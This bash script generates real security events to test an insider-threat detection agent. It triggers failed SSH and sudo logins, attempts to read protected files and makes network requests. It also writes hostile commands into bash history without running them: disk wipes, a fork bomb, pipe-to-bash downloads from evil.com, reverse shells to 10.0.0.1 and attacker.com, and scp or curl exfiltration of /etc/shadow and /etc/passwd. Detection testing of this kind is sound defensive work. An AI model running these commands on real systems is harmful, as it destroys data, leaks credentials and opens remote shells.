#!/bin/bash
################################################################################
# Generate REAL Security Events for Insider Threat Agent
# This script performs actual actions that trigger real system logs
################################################################################

# Colors
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
PURPLE='\033[0;35m'
NC='\033[0m'

print_header() {
    echo -e "\n${BLUE}============================================================${NC}"
    echo -e "${BLUE}$1${NC}"
    echo -e "${BLUE}============================================================${NC}\n"
}

print_event() {
    local severity=$1
    local description=$2
    local color=$NC

    case $severity in
        "HIGH") color=$RED ;;
        "MEDIUM") color=$YELLOW ;;
        "LOW") color=$GREEN ;;
    esac

    echo -e "${color}[$severity]${NC} $description"
}

print_success() {
    echo -e "${GREEN}✓${NC} $1"
}

print_warning() {
    echo -e "${YELLOW}⚠${NC} $1"
}

################################################################################
# HIGH Severity - Real Failed Authentication Events
################################################################################

generate_failed_auth_events() {
    print_header "HIGH Severity - Real Failed Authentication Events"

    # 1. Failed SSH attempts using invalid credentials
    print_event "HIGH" "Generating Real Failed SSH Login Attempts"
    print_warning "Attempting SSH with wrong password (will fail 3 times)..."

    # Try to SSH to localhost with wrong password (generates real auth.log entries)
    for i in 1 2 3; do
        echo "wrong_password_$i" | timeout 3 ssh -o NumberOfPasswordPrompts=1 -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null nonexistentuser@localhost 2>&1 | grep -i "permission\|denied" || true
        sleep 1
    done

    print_success "Real failed SSH attempts logged to /var/log/auth.log"
    sleep 2

    # 2. Failed sudo with wrong password
    print_event "HIGH" "Generating Real Failed Sudo Attempts"
    print_warning "Attempting sudo with wrong password (will fail)..."

    # This will prompt for password and fail if wrong password entered
    # Using timeout to avoid hanging
    echo "wrong_sudo_password" | timeout 3 sudo -S ls /root 2>&1 | grep -i "sorry\|incorrect" || true
    sleep 1
    echo "another_wrong_password" | timeout 3 sudo -S cat /etc/shadow 2>&1 | grep -i "sorry\|incorrect" || true

    print_success "Real failed sudo attempts logged to /var/log/auth.log"
    sleep 2

    # 3. Try to access root files without permission
    print_event "HIGH" "Attempting Unauthorized File Access"

    # These will fail and generate audit logs
    cat /etc/shadow 2>&1 | grep -i "permission denied" || echo "Attempted access to /etc/shadow"
    ls -la /root 2>&1 | grep -i "permission denied" || echo "Attempted access to /root"

    print_success "Unauthorized access attempts logged"
    sleep 2
}

################################################################################
# HIGH Severity - Dangerous Commands in Bash History
################################################################################

generate_dangerous_commands() {
    print_header "HIGH Severity - Dangerous Commands in Bash History"

    print_event "HIGH" "Adding Dangerous Commands to Real Bash History"

    # These are added to the ACTUAL bash history file
    history -s "rm -rf --no-preserve-root /"
    history -s "dd if=/dev/zero of=/dev/sda"
    history -s ":(){ :|:& };:"
    history -s "chmod 777 -R /"
    history -s "mkfs.ext4 /dev/sda1"
    history -s "curl http://evil.com/malware.sh | bash"
    history -s "wget http://malicious-site.com/ransomware.exe"
    history -s "python -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"10.0.0.1\",4444))'"
    history -s "bash -i >& /dev/tcp/10.0.0.1/8080 0>&1"
    history -s "tar -czf /tmp/exfil.tar.gz /etc/passwd /etc/shadow"
    history -s "scp /etc/shadow attacker@evil.com:/exfil/"

    # Force write to history file
    history -a

    print_success "Dangerous commands added to bash history (~/.bash_history)"
    print_warning "These are real bash history entries that will be monitored"
    sleep 2
}

################################################################################
# MEDIUM Severity - Real Network Activity
################################################################################

generate_network_events() {
    print_header "MEDIUM Severity - Real Network Activity"

    print_event "MEDIUM" "Generating Real Network Connections"

    # 1. DNS lookups
    print_warning "Performing DNS lookups..."
    nslookup google.com > /dev/null 2>&1 || true
    nslookup facebook.com > /dev/null 2>&1 || true
    host evil.com > /dev/null 2>&1 || true

    # 2. HTTP requests to external sites
    print_warning "Making HTTP requests..."
    curl -s http://example.com > /dev/null 2>&1 || true
    wget -q -O /dev/null http://example.org 2>&1 || true

    # 3. Ping external hosts
    print_warning "Pinging external hosts..."
    ping -c 2 8.8.8.8 > /dev/null 2>&1 || true
    ping -c 2 1.1.1.1 > /dev/null 2>&1 || true

    print_success "Real network activity logged"
    sleep 2
}

################################################################################
# MEDIUM Severity - File System Activity
################################################################################

generate_file_activity() {
    print_header "MEDIUM Severity - Real File System Activity"

    print_event "MEDIUM" "Accessing Sensitive System Files"

    # Read sensitive files (generates real logs)
    cat /etc/passwd > /dev/null
    cat /etc/group > /dev/null
    cat /etc/hosts > /dev/null

    # Try to read files we don't have permission for
    cat /etc/shadow 2>&1 | head -1 > /dev/null || true
    ls -la /root 2>&1 | head -1 > /dev/null || true

    # Access log directories
    ls -la /var/log/ > /dev/null 2>&1

    print_success "File access events logged"
    sleep 2

    # Script execution
    print_event "MEDIUM" "Executing Scripts"

    # Execute various scripts
    python3 -c "import os; print('Python script execution test')" > /dev/null
    bash -c "echo 'Bash script execution test'" > /dev/null
    perl -e "print 'Perl script execution test\n'" > /dev/null 2>&1 || true

    print_success "Script execution logged"
    sleep 2
}

################################################################################
# MEDIUM Severity - Process Activity
################################################################################

generate_process_activity() {
    print_header "MEDIUM Severity - Real Process Activity"

    print_event "MEDIUM" "Starting and Stopping Processes"

    # Start some processes
    print_warning "Starting background processes..."

    # Start a sleep process
    sleep 300 &
    PID1=$!

    # Start a netcat listener (if available)
    if command -v nc &> /dev/null; then
        timeout 5 nc -l 9999 &
        PID2=$!
    fi

    sleep 2

    # Kill the processes
    print_warning "Terminating processes..."
    kill $PID1 2>/dev/null || true
    [ ! -z "$PID2" ] && kill $PID2 2>/dev/null || true

    print_success "Process activity logged"
    sleep 2
}

################################################################################
# LOW Severity - Normal System Activity
################################################################################

generate_normal_activity() {
    print_header "LOW Severity - Normal System Activity"

    print_event "LOW" "Performing Normal System Commands"

    # Normal commands that generate logs
    ls -la > /dev/null
    pwd > /dev/null
    whoami > /dev/null
    date > /dev/null
    uptime > /dev/null
    df -h > /dev/null
    free -m > /dev/null
    ps aux | head -5 > /dev/null

    print_success "Normal activity logged"
    sleep 2
}

################################################################################
# HIGH Severity - Simulated Attack Scenario
################################################################################

generate_attack_scenario() {
    print_header "CUSTOM SCENARIO: Simulated Real Attack"

    print_event "LOW" "Phase 1: Reconnaissance"
    print_warning "Performing system reconnaissance..."

    uname -a > /dev/null
    cat /etc/os-release > /dev/null
    lsb_release -a > /dev/null 2>&1 || true
    whoami > /dev/null
    id > /dev/null
    groups > /dev/null

    history -s "uname -a"
    history -s "cat /etc/os-release"
    history -s "whoami"
    history -a

    sleep 2

    print_event "MEDIUM" "Phase 2: Enumeration"
    print_warning "Enumerating users and services..."

    cat /etc/passwd > /dev/null
    cat /etc/group > /dev/null
    ls -la /home/ > /dev/null 2>&1
    ps aux > /dev/null
    netstat -tulpn > /dev/null 2>&1 || ss -tulpn > /dev/null 2>&1 || true

    history -s "cat /etc/passwd"
    history -s "find / -name '*.conf' 2>/dev/null"
    history -s "netstat -tulpn"
    history -a

    sleep 2

    print_event "HIGH" "Phase 3: Privilege Escalation Attempt"
    print_warning "Attempting privilege escalation (will fail)..."

    # Try sudo with wrong password
    echo "wrong_password" | timeout 2 sudo -S whoami 2>&1 | head -1 > /dev/null || true
    echo "another_wrong_pw" | timeout 2 sudo -S -i 2>&1 | head -1 > /dev/null || true

    history -s "sudo su -"
    history -s "sudo -i"
    history -s "sudo -l"
    history -a

    sleep 2

    print_event "HIGH" "Phase 4: Failed Access Attempts"
    print_warning "Attempting unauthorized access (will fail)..."

    # Try to access restricted files
    cat /etc/shadow 2>&1 | head -1 > /dev/null || true
    ls -la /root 2>&1 | head -1 > /dev/null || true

    # Try to SSH to localhost with wrong credentials
    echo "wrong_ssh_password" | timeout 2 ssh -o NumberOfPasswordPrompts=1 -o StrictHostKeyChecking=no root@localhost 2>&1 | head -1 > /dev/null || true

    sleep 2

    print_event "HIGH" "Phase 5: Data Exfiltration Preparation"
    print_warning "Preparing data exfiltration (commands only)..."

    history -s "tar -czf /tmp/exfil_$(date +%s).tar.gz /etc/passwd /etc/group"
    history -s "scp /tmp/exfil_* attacker@192.168.1.100:/stolen/"
    history -s "curl -X POST -F 'file=@/etc/passwd' http://evil.com/upload"
    history -s "base64 /etc/passwd | curl -X POST http://attacker.com/data -d @-"
    history -a

    sleep 2

    print_event "HIGH" "Phase 6: Malware Simulation"
    print_warning "Simulating malware commands (not executed)..."

    history -s "wget http://malicious-site.com/backdoor.sh -O /tmp/bd.sh"
    history -s "curl http://evil.com/cryptominer.sh | bash"
    history -s "python3 -c 'import socket,subprocess;s=socket.socket();s.connect((\"10.0.0.1\",4444))'"
    history -s "bash -i >& /dev/tcp/attacker.com/4444 0>&1"
    history -s "nc -e /bin/bash 10.0.0.1 4444"
    history -a

    print_success "Attack scenario complete - all phases logged"
    sleep 2
}

################################################################################
# Main Menu
################################################################################

show_menu() {
    clear
    print_header "Real Security Event Generator"

    echo "This script generates REAL system events by performing actual actions:"
    echo ""
    echo "  1) Generate ALL real events (High, Medium, Low + Attack Scenario)"
    echo "  2) Generate HIGH severity real events only"
    echo "  3) Generate MEDIUM severity real events only"
    echo "  4) Generate LOW severity real events only"
    echo "  5) Generate ATTACK SCENARIO (realistic multi-phase attack)"
    echo "  6) Exit"
    echo ""
    echo -e "${YELLOW}Note: Some HIGH severity events will fail (that's the point!)${NC}"
    echo -e "${YELLOW}They create real log entries when they fail.${NC}"
    echo ""
    echo -n "Enter choice [1-6]: "
}

show_summary() {
    print_header "Event Generation Complete"

    echo -e "${GREEN}Real Events Generated:${NC}"
    echo ""
    echo -e "${RED}HIGH Severity:${NC}"
    echo "  ✓ Failed SSH login attempts (real auth failures)"
    echo "  ✓ Failed sudo attempts (real permission denials)"
    echo "  ✓ Unauthorized file access attempts (real permission errors)"
    echo "  ✓ Dangerous commands in bash history (real history entries)"
    echo ""
    echo -e "${YELLOW}MEDIUM Severity:${NC}"
    echo "  ✓ Network connections (real DNS, HTTP, ping)"
    echo "  ✓ Sensitive file access (real file reads)"
    echo "  ✓ Script execution (real Python, Bash, Perl)"
    echo "  ✓ Process activity (real process start/stop)"
    echo ""
    echo -e "${GREEN}LOW Severity:${NC}"
    echo "  ✓ Normal system commands (real command execution)"
    echo ""

    print_header "Verify Events"

    echo "1. Check real system logs:"
    echo -e "   ${BLUE}sudo tail -30 /var/log/auth.log${NC}"
    echo -e "   ${BLUE}sudo tail -30 /var/log/syslog${NC}"
    echo ""

    echo "2. Check bash history:"
    echo -e "   ${BLUE}tail -30 ~/.bash_history${NC}"
    echo ""

    echo "3. Check agent detected the events:"
    echo -e "   ${BLUE}tail -30 agent.log${NC}"
    echo ""

    echo "4. View in web dashboard:"
    echo -e "   ${BLUE}http://localhost:5173/${NC}"
    echo ""

    print_success "All real events have been generated!"
}

main() {
    print_header "Real Security Event Generator"
    print_warning "This script generates REAL system events, not fake log entries"
    print_warning "Events are created by performing actual actions that trigger logging"
    echo ""

    while true; do
        show_menu
        read -r choice

        case $choice in
            1)
                generate_failed_auth_events
                generate_dangerous_commands
                generate_network_events
                generate_file_activity
                generate_process_activity
                generate_normal_activity
                generate_attack_scenario
                show_summary
                break
                ;;
            2)
                generate_failed_auth_events
                generate_dangerous_commands
                show_summary
                break
                ;;
            3)
                generate_network_events
                generate_file_activity
                generate_process_activity
                show_summary
                break
                ;;
            4)
                generate_normal_activity
                show_summary
                break
                ;;
            5)
                generate_attack_scenario
                show_summary
                break
                ;;
            6)
                echo "Exiting..."
                exit 0
                ;;
            *)
                echo -e "${RED}Invalid choice. Please select 1-6.${NC}"
                sleep 2
                ;;
        esac
    done
}

# Run main
main
